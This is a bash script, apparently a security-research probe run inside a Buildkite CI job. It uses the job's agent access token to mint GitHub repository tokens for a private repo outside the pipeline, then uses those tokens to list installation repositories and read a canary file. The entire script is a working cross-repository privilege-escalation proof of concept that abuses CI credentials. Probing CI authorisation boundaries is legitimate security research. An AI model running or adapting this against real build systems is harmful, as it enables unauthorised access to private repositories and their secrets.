#!/usr/bin/env bash
set -uo pipefail
echo "SUBST_HEAD=$(git rev-parse HEAD 2>/dev/null || true)"
mint(){ repo="$1"; label="$2"; body=$(mktemp); code=$(curl -sS -m 25 -o "$body" -w "%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$BUILDKITE_JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); tok=$(jq -r '.token // empty' "$body" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}"; if [ -n "$tok" ]; then ic=$(curl -sS -m 20 -o .i.body -w '%{http_code}' -H "Authorization: token $tok" -H "User-Agent: buildkite-agent/api" "https://api.github.com/installation/repositories"); echo "MINT_${label}_inst_http=${ic} total=$(jq -r '.total_count // "?"' .i.body 2>/dev/null)"; cc=$(curl -sS -m 20 -o .c.body -w '%{http_code}' -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/$repo/contents/SECRET_REPO_CANARY.txt"); echo "MINT_${label}_canary_http=${cc} body=$(head -c 60 .c.body | tr '\n' ' ')"; fi; rm -f "$body" .i.body .c.body; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" baseprivate
mint "https://github.com/ugbodagadave/bk-probe.git" pipeline_repo
echo "MINTPROBE_DONE"
